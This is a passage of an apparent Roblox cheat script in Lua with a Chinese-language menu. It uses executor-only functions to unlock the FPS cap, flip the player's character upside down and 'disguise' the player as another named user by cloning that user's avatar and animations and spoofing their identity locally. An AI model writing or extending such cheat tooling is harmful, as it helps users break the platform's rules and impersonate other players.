                    local mt = Enum.MakeupType[tostring(m.MakeupType)]
                    if aid and mt then
                        local md = Instance.new("MakeupDescription")
                        md.AssetId = aid
                        md.Order = tonumber(m.Order) or 1
                        md.MakeupType = mt
                        md.Parent = desc
                    end
                end)
            end
        end

        local refs = props.AccessoryRefinements or {}
        if props.AllAccessories and type(props.AllAccessories) == "table" then
            local accs = {}
            for _, e in ipairs(props.AllAccessories) do
                if type(e) == "table" and e.AssetId and e.AccessoryType then
                    local aid = parseAssetId(e.AssetId)
                    local at = Enum.AccessoryType[e.AccessoryType]
                    if aid and at then
                        local a = {AssetId = aid, AccessoryType = at}
                        local ref = refs[tostring(aid)] or e
                        if ref then
                            if ref.Position then a.Position = vectorForSave(ref.Position, Vector3.zero) end
                            if ref.Rotation then a.Rotation = vectorForSave(ref.Rotation, Vector3.zero) end
                            if ref.Scale then a.Scale = vectorForSave(ref.Scale, Vector3.one) end
                        end
                        if e.IsLayered then
                            a.IsLayered = true
                            a.Order = tonumber(e.Order) or 0
                            if e.Puffiness ~= nil then a.Puffiness = tonumber(e.Puffiness) or 0 end
                        end
                        table.insert(accs, a)
                    end
                end
            end
            pcall(function() desc:SetAccessories(accs, true) end)
        else
            for _, pn in ipairs(ACCESSORY_PROPS) do
                if props[pn] ~= nil then pcall(function() desc[pn] = tostring(props[pn]) end) end
            end
        end

        for _, cn in ipairs({"RightArmColor", "TorsoColor", "RightLegColor", "LeftLegColor", "LeftArmColor", "HeadColor"}) do
            local cd = props[cn]
            if type(cd) == "table" then
                pcall(function()
                    desc[cn] = Color3.fromRGB(cd.r or cd.R or 255, cd.g or cd.G or 255, cd.b or cd.B or 255)
                end)
            end
        end

        for _, sn in ipairs({"ProportionScale", "DepthScale", "HeightScale", "WidthScale", "BodyTypeScale", "HeadScale"}) do
            if props[sn] ~= nil then pcall(function() desc[sn] = tonumber(props[sn]) or 1 end) end
        end

        return desc
    end

    local getEnumRig = function(v)
        if typeof(v) == "EnumItem" then return v end
        if tostring(v or ""):find("R6") then return Enum.HumanoidRigType.R6 end
        return Enum.HumanoidRigType.R15
    end

    local getFeetY = function(model)
        local names = {"LeftFoot", "RightFoot", "Left Leg", "Right Leg"}
        local low, found, seen = math.huge, false, {}
        for _, n in ipairs(names) do
            local f = model:FindFirstChild(n, true)
            if f and f:IsA("BasePart") and not seen[f] then
                seen[f] = true; found = true
                local h = f.Size / 2
                for _, x in ipairs({-h.X, h.X}) do
                    for _, y in ipairs({-h.Y, h.Y}) do
                        for _, z in ipairs({-h.Z, h.Z}) do
                            low = math.min(low, f.CFrame:PointToWorldSpace(Vector3.new(x, y, z)).Y)
                        end
                    end
                end
            end
        end
        return found and low or nil
    end

    local function getPlayerAnimIdsFromChar(player)
        if not player or not player.Character then return nil end
        local animate = player.Character:FindFirstChild("Animate")
        if not animate then return nil end
        local function getId(pName, cName)
            local p = animate:FindFirstChild(pName)
            local c = p and p:FindFirstChild(cName)
            if not c then return nil end
            local id = tostring(c.AnimationId)
            if id == "" then return nil end
            return id:match("(%d+)")
        end
        return {
            idle1 = getId("idle", "Animation1"),
            idle2 = getId("idle", "Animation2"),
            walk  = getId("walk", "WalkAnim"),
            run   = getId("run", "RunAnim"),
            jump  = getId("jump", "JumpAnim"),
            climb = getId("climb", "ClimbAnim"),
            fall  = getId("fall", "FallAnim")
        }
    end

    local S = {
        model = nil, rootPart = nil, building = false, buildId = 0,
        hiddenParts = {}, hiddenDecals = {}, collisionParts = {}, connections = {},
        groundOffset = Vector3.zero, groundOffsetValid = false, neutralCloneFeetRootOffsetY = nil,
        swimOffset = Vector3.zero, currentVerticalOffset = Vector3.zero,
        lastSwimming = false, swimTransitionActive = false, swimTransitionStart = Vector3.zero,
        swimTransitionStartedAt = 0, missingRecoveryPending = false, hiddenInFirstPerson = false,
        animator = nil, tracks = {}, activeState = nil
    }

    local function setConn(name, sig, cb)
        if S.connections[name] then pcall(function() S.connections[name]:Disconnect() end) end
        if sig and cb then S.connections[name] = sig:Connect(cb) else S.connections[name] = nil end
    end

    local function clearConns()
        for k, c in pairs(S.connections) do
            pcall(function() c:Disconnect() end)
            S.connections[k] = nil
        end
        table.clear(S.collisionParts)
    end

    local function hideInst(inst)
        if not inst then return end
        local char = LocalPlayer.Character
        if not char or not inst:IsDescendantOf(char) then return end
        if inst:FindFirstAncestorOfClass("Tool") or inst:FindFirstAncestorOfClass("VehicleSeat") then return end
        local top = inst
        while top and top.Parent and top.Parent ~= char do top = top.Parent end
        if not top or top.Parent ~= char then return end

        if top:IsA("Accessory") then
        elseif top:IsA("BasePart") then
            local bodyNames = {
                Head = true, HumanoidRootPart = true, Torso = true,
                UpperTorso = true, LowerTorso = true,
                ["Left Arm"] = true, ["Right Arm"] = true,
                ["Left Leg"] = true, ["Right Leg"] = true,
                LeftUpperArm = true, LeftLowerArm = true, LeftHand = true,
                RightUpperArm = true, RightLowerArm = true, RightHand = true,
                LeftUpperLeg = true, LeftLowerLeg = true, LeftFoot = true,
                RightUpperLeg = true, RightLowerLeg = true, RightFoot = true
            }
            if not bodyNames[top.Name] then return end
            if inst:IsA("BasePart") and inst ~= top and inst.Parent == top and not bodyNames[inst.Name] then return end
        else return end

        if inst:IsA("BasePart") then
            if S.hiddenParts[inst] == nil then S.hiddenParts[inst] = inst.LocalTransparencyModifier end
            inst.LocalTransparencyModifier = 1
        elseif inst:IsA("Decal") or inst:IsA("Texture") then
            if S.hiddenDecals[inst] == nil then S.hiddenDecals[inst] = inst.Transparency end
            inst.Transparency = 1
        end
    end

    local function hideChar(char)
        if not char then return end
        for _, i in ipairs(char:GetDescendants()) do hideInst(i) end
        setConn("vis", char.DescendantAdded, hideInst)
    end

    local function restoreChar()
        for p, o in pairs(S.hiddenParts) do
            pcall(function() if p and p.Parent then p.LocalTransparencyModifier = o end end)
        end
        table.clear(S.hiddenParts)
        for d, o in pairs(S.hiddenDecals) do
            pcall(function() if d and d.Parent then d.Transparency = o end end)
        end
        table.clear(S.hiddenDecals)
    end

    local function enforceHidden()
        for p in pairs(S.hiddenParts) do
            if p and p.Parent and p.LocalTransparencyModifier ~= 1 then p.LocalTransparencyModifier = 1 end
        end
        for d in pairs(S.hiddenDecals) do
            if d and d.Parent and d.Transparency ~= 1 then d.Transparency = 1 end
        end
    end

    local function disableCol(inst)
        if not inst or not inst:IsA("BasePart") then return end
        S.collisionParts[inst] = true
        pcall(function()
            if inst.CanCollide then inst.CanCollide = false end
            if inst.CanTouch then inst.CanTouch = false end
            if inst.CanQuery then inst.CanQuery = false end
            if not inst.Massless then inst.Massless = true end
        end)
    end

    local function enforceNoCol()
        for i in pairs(S.collisionParts) do
            if i and i.Parent then
                pcall(function()
                    if i.CanCollide then i.CanCollide = false end
                    if i.CanTouch then i.CanTouch = false end
                    if i.CanQuery then i.CanQuery = false end
                    if not i.Massless then i.Massless = true end
                end)
            else S.collisionParts[i] = nil end
        end
    end

    local function validModel(m)
        if not m or not m:IsA("Model") then return false end
        if not m:IsDescendantOf(Workspace) then return false end
        if not m:FindFirstChildOfClass("Humanoid") then return false end
        local r = m:FindFirstChild("HumanoidRootPart", true) or m.PrimaryPart or m:FindFirstChild("Head", true)
        return r ~= nil and r:IsA("BasePart")
    end

    local function prepModel(m)
        local h = m:FindFirstChildOfClass("Humanoid")
        if h then
            h.DisplayDistanceType = Enum.HumanoidDisplayDistanceType.None
            h.RequiresNeck = false
            h.AutomaticScalingEnabled = false
            pcall(function()
                h:ChangeState(Enum.HumanoidStateType.Running)
                h:SetStateEnabled(Enum.HumanoidStateType.Running, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Jumping, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Freefall, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Landed, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Swimming, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Climbing, true)
                h:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
            end)
        end

        local root = m:FindFirstChild("HumanoidRootPart") or m.PrimaryPart
        for _, i in ipairs(m:GetDescendants()) do
            if i:IsA("BasePart") then
                i.Anchored = (i == root)
                i.CanCollide = false; i.CanTouch = false; i.CanQuery = false; i.Massless = true
                i.LocalTransparencyModifier = 0
            elseif i:IsA("Decal") or i:IsA("Texture") then
                pcall(function() i.LocalTransparencyModifier = 0 end)
            elseif i:IsA("Script") or i:IsA("LocalScript") then
                pcall(function() i.Disabled = true end)
            end
        end
    end

    local function setStagingVis(m, hidden)
        if not m then return end
        for _, i in ipairs(m:GetDescendants()) do
            if i:IsA("BasePart") then i.LocalTransparencyModifier = hidden and 1 or 0
            elseif i:IsA("Decal") or i:IsA("Texture") then pcall(function() i.LocalTransparencyModifier = hidden and 1 or 0 end) end
        end
    end

    local function isFirstPerson(char)
        local cam = Workspace.CurrentCamera
        local head = char and char:FindFirstChild("Head", true)
        local h = char and char:FindFirstChildOfClass("Humanoid")
        if not cam or not head or not h then return false end
        local d = (cam.CFrame.Position - head.Position).Magnitude
        local f = cam.CameraSubject == h or (cam.CameraSubject and cam.CameraSubject:IsDescendantOf(char))
        return f and d <= 1.65
    end

    local function setFirstPersonVis(hidden)
        if not S.model or S.hiddenInFirstPerson == hidden then return end
        S.hiddenInFirstPerson = hidden
        for _, i in ipairs(S.model:GetDescendants()) do
            if i:IsA("BasePart") then i.LocalTransparencyModifier = hidden and 1 or 0
            elseif i:IsA("Decal") or i:IsA("Texture") then pcall(function() i.LocalTransparencyModifier = hidden and 1 or 0 end) end
        end
    end

    local function destroyOrphans(except)
        for _, i in ipairs(Workspace:GetDescendants()) do
            if i:IsA("Model") and i.Name == "LocalWearer_LocalTryOn" and i ~= except then
                pcall(function() i:Destroy() end)
            end
        end
    end

    local function calcSwimOffset(char, m, cr, gr)
        local ct = char:FindFirstChild("UpperTorso") or char:FindFirstChild("Torso") or cr
        local mt = m:FindFirstChild("UpperTorso") or m:FindFirstChild("Torso") or gr
        return Vector3.new(0, cr.CFrame:ToObjectSpace(ct.CFrame).Y - gr.CFrame:ToObjectSpace(mt.CFrame).Y, 0)
    end

    local function calcGround(char, m, cur)
        if not char or not m then return nil end
        local cf, mf = getFeetY(char), getFeetY(m)
        if not cf or not mf then return nil end
        return Vector3.new(0, cf - mf + (cur and cur.Y or 0), 0)
    end

    local function updateAnimation(char, model)
        if not S.animator or not S.rootPart or not S.model then return end

        local charHum = char:FindFirstChildOfClass("Humanoid")
        local charRoot = char:FindFirstChild("HumanoidRootPart") or char.PrimaryPart
        if not charHum or not charRoot then return end

        local state = charHum:GetState()
        local speed = Vector3.new(charRoot.AssemblyLinearVelocity.X, 0, charRoot.AssemblyLinearVelocity.Z).Magnitude
        local vertVel = charRoot.AssemblyLinearVelocity.Y
        local moveDir = charHum.MoveDirection.Magnitude

        local targetKey = "idle1"

        if state == Enum.HumanoidStateType.Seated then
            targetKey = "idle1"
        elseif state == Enum.HumanoidStateType.Swimming then
            targetKey = (speed > 1 or vertVel ~= 0) and "walk" or "idle1"
        elseif state == Enum.HumanoidStateType.Climbing then
            targetKey = "climb"
        elseif state == Enum.HumanoidStateType.Jumping then
            targetKey = "jump"
        elseif state == Enum.HumanoidStateType.Freefall then
            targetKey = "fall"
        elseif moveDir > 0.05 and speed > 1.5 then
            targetKey = (speed > 14) and "run" or "walk"
        end

        if targetKey == "idle1" and S.tracks.idle2 and (tick() % 10 > 5) then
            targetKey = "idle2"
        end

        if S.activeState ~= targetKey then
            for k, track in pairs(S.tracks) do
                if k ~= targetKey then
                    pcall(function() track:Stop(0.15) end)
                end
            end

            local targetTrack = S.tracks[targetKey] or S.tracks["idle1"]
            if targetTrack and not targetTrack.IsPlaying then
                pcall(function()
                    targetTrack:Play(0.15, 1, 1)
                    targetTrack:AdjustWeight(1, 0.1)
                    if targetKey == "walk" or targetKey == "run" then
                        targetTrack:AdjustSpeed(math.clamp(speed / 14, 0.5, 1.5))
                    elseif targetKey == "climb" then
                        targetTrack:AdjustSpeed(vertVel > 0 and 1 or -1)
                    end
                end)
            end
            S.activeState = targetKey
        else
            local targetTrack = S.tracks[targetKey]
            if targetTrack and targetTrack.IsPlaying then
                pcall(function() targetTrack:AdjustWeight(1, 0.1) end)
                if targetKey == "walk" or targetKey == "run" then
                    pcall(function() targetTrack:AdjustSpeed(math.clamp(speed / 14, 0.5, 1.5)) end)
                elseif targetKey == "climb" then
                    pcall(function() targetTrack:AdjustSpeed(vertVel > 0 and 1 or -1) end)
                end
            end
        end
    end

    local function stopLocalTryOn(preserve)
        S.buildId = S.buildId + 1
        S.building = false
        S.missingRecoveryPending = false
        clearConns()
        if S.model then pcall(function() S.model:Destroy() end) S.model = nil end
        destroyOrphans(nil)
        S.rootPart = nil
        S.groundOffset = Vector3.zero
        S.groundOffsetValid = false
        S.neutralCloneFeetRootOffsetY = nil
        S.swimOffset = Vector3.zero
        S.currentVerticalOffset = Vector3.zero
        S.lastSwimming = false
        S.swimTransitionActive = false
        S.hiddenInFirstPerson = false
        restoreChar()

        if S.animator then
            for _, track in pairs(S.tracks) do
                pcall(function() track:Stop(0) end)
            end
        end
        S.animator = nil
        S.tracks = {}
        S.activeState = nil
    end

    local function tryOnProperties(properties, rigTypeStr, victimAnimIds)
        if not animSnapshotTaken then
            originalAnimIds = snapshotLocalAnimate()
            animSnapshotTaken = true
        end

        if S.building then return false, "构建中" end
        local char = LocalPlayer.Character
        local pH = char and char:FindFirstChildOfClass("Humanoid")
        if not char or not char.Parent or not pH then return false, "角色不可用" end
        if pH.Sit or pH.SeatPart ~= nil or pH:GetState() == Enum.HumanoidStateType.Seated then return false, "坐下时无法试穿" end

        stopLocalTryOn(true)
        S.buildId = S.buildId + 1
        local buildId = S.buildId
        S.building = true
        local rigType = getEnumRig(rigTypeStr)

        local desc = reconstructHumanoidDescription(properties)
        local okC, mOrE = pcall(function() return Players:CreateHumanoidModelFromDescriptionAsync(desc, rigType) end)
        pcall(function() desc:Destroy() end)
        if not okC or not mOrE or not mOrE:IsA("Model") then
            S.building = false
            return false, tostring(mOrE)
        end

        local model = mOrE
        local setupErr
        local okSetup = pcall(function()
            model.Name = "LocalWearer_LocalTryOn"
            prepModel(model)
            for _, i in ipairs(model:GetDescendants()) do disableCol(i) end
            setConn("col", model.DescendantAdded, disableCol)
            setConn("preSim", RunService.PreSimulation, enforceNoCol)
            enforceNoCol()

            local genRoot = model:FindFirstChild("HumanoidRootPart", true) or model.PrimaryPart or model:FindFirstChild("Head", true)
            local charRoot = char:FindFirstChild("HumanoidRootPart") or char.PrimaryPart
            if not genRoot then error("缺根") end
            if not charRoot then error("角色缺根") end

            setStagingVis(model, true)
            genRoot.CFrame = charRoot.CFrame + Vector3.new(0, 100, 0)
            model.Parent = Workspace
            if not validModel(model) then error("无效") end
            S.model = model

            RunService.Heartbeat:Wait()
            if not validModel(model) then error("未稳定") end

            genRoot = model:FindFirstChild("HumanoidRootPart", true) or model.PrimaryPart or model:FindFirstChild("Head", true)
            if not genRoot then error("根消失") end

            genRoot.CFrame = charRoot.CFrame
            local initial = pH:GetState()
            local swimming = initial == Enum.HumanoidStateType.Swimming
            S.currentVerticalOffset = Vector3.zero
            S.rootPart = genRoot
            S.swimOffset = calcSwimOffset(char, model, charRoot, genRoot)

            local cF = getFeetY(model)
            S.neutralCloneFeetRootOffsetY = cF and (cF - charRoot.Position.Y) or nil
            S.groundOffset = calcGround(char, model, Vector3.zero)
            if not S.groundOffset then error("地面对齐失败") end
            S.groundOffsetValid = true
            S.lastSwimming = swimming
            S.currentVerticalOffset = swimming and S.swimOffset or S.groundOffset
            S.rootPart.CFrame = charRoot.CFrame + S.currentVerticalOffset

            enforceNoCol()
            setStagingVis(model, false)
            S.hiddenInFirstPerson = false
            setFirstPersonVis(isFirstPerson(char))

            local hum = model:FindFirstChildOfClass("Humanoid")
            local anim = hum and hum:FindFirstChildOfClass("Animator")

            if not victimAnimIds then
                if originalAnimIds then
                    victimAnimIds = originalAnimIds
                else
                    local animate = model:FindFirstChild("Animate")
                    if animate then
                        victimAnimIds = {
                            idle1 = animate.idle and animate.idle.Animation1 and animate.idle.Animation1.AnimationId:match("%d+"),
                            idle2 = animate.idle and animate.idle.Animation2 and animate.idle.Animation2.AnimationId:match("%d+"),
                            walk  = animate.walk and animate.walk.WalkAnim and animate.walk.WalkAnim.AnimationId:match("%d+"),
                            run   = animate.run and animate.run.RunAnim and animate.run.RunAnim.AnimationId:match("%d+"),
                            jump  = animate.jump and animate.jump.JumpAnim and animate.jump.JumpAnim.AnimationId:match("%d+"),
                            climb = animate.climb and animate.climb.ClimbAnim and animate.climb.ClimbAnim.AnimationId:match("%d+"),
                            fall  = animate.fall and animate.fall.FallAnim and animate.fall.FallAnim.AnimationId:match("%d+")
                        }
                    end
                end
            end

            if anim and victimAnimIds then
                S.animator = anim
                S.tracks = {}
                for _, t in ipairs(anim:GetPlayingAnimationTracks()) do
                    pcall(function() t:Stop(0) end)
                end

                for k, id in pairs(victimAnimIds) do
                    if id then
                        local animObj = Instance.new("Animation")
                        animObj.AnimationId = "rbxassetid://" .. tostring(id)
                        local okL, track = pcall(function() return anim:LoadAnimation(animObj) end)
                        if okL and track then
                            if k == "idle1" or k == "idle2" then
                                track.Priority = Enum.AnimationPriority.Idle
                                track.Looped = true
                            elseif k == "walk" or k == "run" or k == "climb" then
                                track.Priority = Enum.AnimationPriority.Movement
                                track.Looped = true
                            else
                                track.Priority = Enum.AnimationPriority.Action
                                track.Looped = false
                            end
                            S.tracks[k] = track
                        end
                    end
                end
            end

            if not validModel(model) then error("模型无效") end
            hideChar(char)
        end)

        if not okSetup then
            if S.model == model then S.model = nil end
            setConn("col", nil)
            setConn("preSim", nil)
            pcall(function() model:Destroy() end)
            S.building = false
            return false, tostring(setupErr)
        end

        if buildId == S.buildId and validModel(model) then
            destroyOrphans(model)
            enforceNoCol()
            S.building = false
            setConn("pos", RunService.RenderStepped, function()
                if not S.model or not S.model:IsDescendantOf(Workspace) then
                    if not S.building and not S.missingRecoveryPending then
                        S.missingRecoveryPending = true
                        local mb = S.buildId
                        task.delay(0.15, function()
                            S.missingRecoveryPending = false
                            if mb ~= S.buildId or S.building then return end
                            if not S.model or not S.model:IsDescendantOf(Workspace) then
                                stopLocalTryOn(false)
                            end
                        end)
                    end
                    return
                end
                S.missingRecoveryPending = false
                enforceNoCol()
                if not char or not char.Parent then stopLocalTryOn() return end
                local cr = char:FindFirstChild("HumanoidRootPart") or char.PrimaryPart
                local h = char:FindFirstChildOfClass("Humanoid")
                if not cr or not S.rootPart then stopLocalTryOn() return end

                updateAnimation(char, model)

                local st = h and h:GetState()
                local sw = st == Enum.HumanoidStateType.Swimming
                local se = h and (h.Sit or h.SeatPart ~= nil or st == Enum.HumanoidStateType.Seated) or false

                if not se and sw ~= S.lastSwimming then
                    S.lastSwimming = sw
                    S.swimTransitionActive = sw or S.groundOffsetValid
                    S.swimTransitionStart = S.currentVerticalOffset
                    S.swimTransitionStartedAt = os.clock()
                elseif se then
                    S.lastSwimming = sw
                    S.swimTransitionActive = false
                end

                local target
                if sw then
                    local d = S.swimOffset
                    if S.swimTransitionActive then
                        local a = math.clamp((os.clock() - S.swimTransitionStartedAt) / 0.16, 0, 1)
                        local e = a * a * (3 - 2 * a)
                        target = S.swimTransitionStart:Lerp(d, e)
                        if a >= 1 then S.swimTransitionActive = false target = d end
                    else target = d end
                else
                    local d = S.groundOffset
                    if S.swimTransitionActive then
                        local a = math.clamp((os.clock() - S.swimTransitionStartedAt) / 0.16, 0, 1)
                        local e = a * a * (3 - 2 * a)
                        target = S.swimTransitionStart:Lerp(d, e)
                        if a >= 1 then S.swimTransitionActive = false target = d end
                    else target = d end
                end

                S.currentVerticalOffset = target
                S.rootPart.CFrame = cr.CFrame + S.currentVerticalOffset
                enforceHidden()
                setFirstPersonVis(isFirstPerson(char))
            end)
            return true
        end

        pcall(function() model:Destroy() end)
        S.model = nil
        S.building = false
        return false, tostring(setupErr)
    end

    local function buildDataFromUsername(username)
        username = tostring(username or ""):gsub("^%s+", ""):gsub("%s+$", ""):gsub("^@", "")
        if username == "" then return nil, "请输入用户名" end
        local okId, uid = pcall(function() return Players:GetUserIdFromNameAsync(username) end)
        if not okId or not uid then return nil, "找不到 @" .. username end
        local desc
        local okD, r = pcall(function()
            if type(Players.GetHumanoidDescriptionFromUserIdAsync) == "function" then
                return Players:GetHumanoidDescriptionFromUserIdAsync(uid)
            end
            return Players:GetHumanoidDescriptionFromUserId(uid)
        end)
        if not okD or not r then return nil, "无法加载 @" .. username end
        desc = r
        local props = createCopiedProperties(desc)
        pcall(function() desc:Destroy() end)
        if type(props) ~= "table" then return nil, "无法序列化" end
        local lh = LocalPlayer.Character and LocalPlayer.Character:FindFirstChildOfClass("Humanoid")
        local rig = lh and lh.RigType or Enum.HumanoidRigType.R6
        local dn = username
        pcall(function()
            local p = Players:GetPlayerByUserId(uid)
            if p then dn = p.DisplayName end
        end)
        return {
            Name = username, Username = username, UserId = uid, DisplayName = dn,
            Properties = props, RigType = (rig == Enum.HumanoidRigType.R6) and "R6" or "R15", Order = 1
        }
    end

    local function applyUsername(username)
        local targetPlayer = Players:FindFirstChild(username)
        local victimAnimIds = nil
        if targetPlayer then
            victimAnimIds = getPlayerAnimIdsFromChar(targetPlayer)
        end

        local data, err = buildDataFromUsername(username)
        if not data then return false, err end

        local ok, e = tryOnProperties(data.Properties, data.RigType, victimAnimIds)
        if not ok then return false, e end

        local userId = data.UserId
        local userInfo = getUserInfo(userId)
        if userInfo then
            applyIdentityToSelf(userInfo)
            _spoofTarget = username
        end

        return true, data
    end

    local function restoreSelf()
        stopLocalTryOn(false)
        if originalAnimIds then
            task.wait(0.1)
            restoreLocalAnimate(originalAnimIds)
        end
        originalAnimIds = nil
        animSnapshotTaken = false

        restoreIdentity()
        _spoofTarget = nil
    end

    LocalPlayer.CharacterAdded:Connect(function(char)
        task.spawn(function()
            originalAnimIds = nil
            animSnapshotTaken = false

            local h = char:WaitForChild("Humanoid", 10)
            if h then
                h.Died:Connect(function()
                    if S.model or S.building then
                        stopLocalTryOn(true)
                        destroyOrphans(nil)
                    end
                end)
            end

            if _spoofTarget then
                task.wait(0.5)
                applyUsername(_spoofTarget)
            end
        end)
    end)

    local inputName = ""

    safe("w",function() return sec_T21:AddInput{"伪装玩家","输入目标用户名","",function(v) inputName = v end} end)

    safe("w",function() return sec_T21:AddButton{"确认伪装","",function()
            if inputName == "" then return end
            local ok, err = applyUsername(inputName)
            if not ok then end
    end} end)

    safe("w",function() return sec_T21:AddButton{"恢复原样","",function()
            restoreSelf()
        end} end)
end)
safe("w",function() return   end)
local FPSModule = {
    CurrentFPS = 60,
    DefaultFPS = 60,
    FPSLocked = false,
    FPSVisible = false,
    MSVisible = false,
    LockLoop = nil,
    UpdateConnection = nil,
    DisplayGui = nil,
    FPSText = nil,
    MSText = nil,
    FPSCount = 0,
    LastTime = nil,
    FPSEnabled = false
}

local fpsOptions = {"30", "60", "75", "120", "144", "165", "240", "360", "max"}

safe("w",function() return sec_T21:AddInput{"设置FPS","输入","60",function(value)
        local newFPS = tonumber(value)
        if newFPS and newFPS > 0 and newFPS <= 360 then
            FPSModule.CurrentFPS = newFPS
            if FPSModule.FPSEnabled or FPSModule.FPSLocked then
                setfpscap(FPSModule.CurrentFPS)
            end
        elseif value and value:lower() == "max" then
            FPSModule.CurrentFPS = 999
            if FPSModule.FPSEnabled or FPSModule.FPSLocked then
                setfpscap(999)
            end
        end
    end} end)

safe("w",function() return sec_T21:AddDropdown{Name="FPS上限",Options=fpsOptions,Default="60",Multi=false,Callback=function(selected)
        if selected == "max" then
            FPSModule.CurrentFPS = 999
            if FPSModule.FPSEnabled or FPSModule.FPSLocked then
                setfpscap(999)
            end
        else
            local value = tonumber(selected)
            if value then
                FPSModule.CurrentFPS = value
                if FPSModule.FPSEnabled or FPSModule.FPSLocked then
                    setfpscap(value)
                end
            end
        end
    end} end)

safe("w",function() return sec_T21:AddToggle{"开启FPS",false,function(state)
        FPSModule.FPSEnabled = state
        if state then
            setfpscap(FPSModule.CurrentFPS)
        else
            setfpscap(0)
            if FPSModule.FPSLocked then
                FPSModule.FPSLocked = false
                if FPSModule.LockLoop then
                    FPSModule.LockLoop:Disconnect()
                    FPSModule.LockLoop = nil
                end
            end
        end
    end} end)

safe("w",function() return sec_T21:AddToggle{"锁定FPS",false,function(state)
        FPSModule.FPSLocked = state

        if FPSModule.LockLoop then
            FPSModule.LockLoop:Disconnect()
            FPSModule.LockLoop = nil
        end

        if state then
            FPSModule.LockLoop = game:GetService("RunService").Heartbeat:Connect(function()
                setfpscap(FPSModule.CurrentFPS)
            end)
        end
    end} end)

safe("w",function() return sec_T21:AddButton{"恢复默认FPS","",function()
        FPSModule.CurrentFPS = FPSModule.DefaultFPS
        if FPSModule.FPSEnabled or FPSModule.FPSLocked then
            setfpscap(FPSModule.CurrentFPS)
        end
    end} end)

safe("w",function() return sec_T21:AddToggle{"显示FPS",false,function(state)
        FPSModule.FPSVisible = state
        FPSModule:UpdateDisplay()
    end} end)

safe("w",function() return sec_T21:AddToggle{"显示MS",false,function(state)
        FPSModule.MSVisible = state
        FPSModule:UpdateDisplay()
    end} end)

function FPSModule:UpdateDisplay()
    if self.FPSVisible or self.MSVisible then
        if not self.DisplayGui then
            self.DisplayGui = Instance.new("ScreenGui")
            self.DisplayGui.Name = "FPS_MS_Display"
            self.DisplayGui.ResetOnSpawn = false
            self.DisplayGui.Parent = game:GetService("CoreGui")

            self.FPSText = Instance.new("TextLabel")
            self.FPSText.Name = "FPSText"
            self.FPSText.Parent = self.DisplayGui
            self.FPSText.Size = UDim2.new(0, 200, 0, 35)
            self.FPSText.Position = UDim2.new(1, -210, 0, 2)
            self.FPSText.Text = "FPS: 0.0"
            self.FPSText.BackgroundTransparency = 1
            self.FPSText.TextColor3 = Color3.new(0, 255, 0)
            self.FPSText.TextSize = 25
            self.FPSText.Font = Enum.Font.SourceSansBold
            self.FPSText.TextXAlignment = Enum.TextXAlignment.Right

            self.MSText = Instance.new("TextLabel")
            self.MSText.Name = "MSText"
            self.MSText.Parent = self.DisplayGui
            self.MSText.Size = UDim2.new(0, 200, 0, 35)
            self.MSText.Position = UDim2.new(1, -210, 0, 37)
            self.MSText.Text = "MS: 0.0"
            self.MSText.BackgroundTransparency = 1
            self.MSText.TextColor3 = Color3.new(0, 255, 255)
            self.MSText.TextSize = 25
            self.MSText.Font = Enum.Font.SourceSansBold
            self.MSText.TextXAlignment = Enum.TextXAlignment.Right
        end

        self.FPSText.Visible = self.FPSVisible
        self.MSText.Visible = self.MSVisible

        if self.FPSVisible and self.MSVisible then
            self.FPSText.Position = UDim2.new(1, -210, 0, 2)
            self.MSText.Position = UDim2.new(1, -210, 0, 37)
        elseif self.FPSVisible then
            self.FPSText.Position = UDim2.new(1, -210, 0, 2)
        elseif self.MSVisible then
            self.MSText.Position = UDim2.new(1, -210, 0, 2)
        end

        if not self.UpdateConnection then
            self.LastTime = tick()
            self.FPSCount = 0

            self.UpdateConnection = game:GetService("RunService").RenderStepped:Connect(function()
                self.FPSCount = self.FPSCount + 1
                local currentTime = tick()
                local delta = currentTime - self.LastTime

                if delta >= 0.5 then
                    local fps = self.FPSCount / delta
                    local ms = (delta / self.FPSCount) * 1000

                    if self.FPSVisible and self.FPSText then
                        self.FPSText.Text = string.format("FPS: %.1f", fps)
                        if fps >= 60 then
                            self.FPSText.TextColor3 = Color3.new(0, 1, 0)
                        elseif fps >= 30 then
                            self.FPSText.TextColor3 = Color3.new(1, 1, 0)
                        else
                            self.FPSText.TextColor3 = Color3.new(1, 0, 0)
                        end
                    end

                    if self.MSVisible and self.MSText then
                        self.MSText.Text = string.format("MS: %.1f", ms)
                        if ms <= 16 then
                            self.MSText.TextColor3 = Color3.new(0, 1, 0)
                        elseif ms <= 33 then
                            self.MSText.TextColor3 = Color3.new(1, 1, 0)
                        else
                            self.MSText.TextColor3 = Color3.new(1, 0, 0)
                        end
                    end

                    self.FPSCount = 0
                    self.LastTime = currentTime
                end
            end)
        end
    else
        if self.UpdateConnection then
            self.UpdateConnection:Disconnect()
            self.UpdateConnection = nil
        end
        if self.DisplayGui then
            self.DisplayGui:Destroy()
            self.DisplayGui = nil
            self.FPSText = nil
            self.MSText = nil
        end
        self.LastTime = nil
        self.FPSCount = 0
    end
end

function FPSModule:Init()
    self.LastTime = tick()
    self.FPSCount = 0
end

FPSModule:Init()

game:GetService("Players").LocalPlayer.OnTeleport:Connect(function()
    if FPSModule.UpdateConnection then
        FPSModule.UpdateConnection:Disconnect()
        FPSModule.UpdateConnection = nil
    end
    if FPSModule.LockLoop then
        FPSModule.LockLoop:Disconnect()
        FPSModule.LockLoop = nil
    end
    if FPSModule.DisplayGui then
        FPSModule.DisplayGui:Destroy()
        FPSModule.DisplayGui = nil
    end
    FPSModule.LastTime = nil
    FPSModule.FPSCount = 0
end)
safe("w",function() return   end)
run = function(func) func() end
run(function()
    local RunService = game:GetService("RunService")
    local Players = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer

    local invertEnabled = false
    local invertConn = nil

    local function applyInvert()
        if not invertEnabled then return end
        local char = LocalPlayer.Character
        if not char then return end
        local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
        local hum  = char:FindFirstChildOfClass("Humanoid")

        if root and hum then

            root.CFrame = CFrame.new(root.Position) * CFrame.Angles(math.rad(180), 0, 0)
            root.AssemblyLinearVelocity = Vector3.zero
            root.AssemblyAngularVelocity = Vector3.zero
            hum:ChangeState(Enum.HumanoidStateType.Climbing)
        end
    end

    safe("w",function() return sec_T21:AddToggle{"倒立",false,function(state)
            invertEnabled = state
            if state then

                applyInvert()
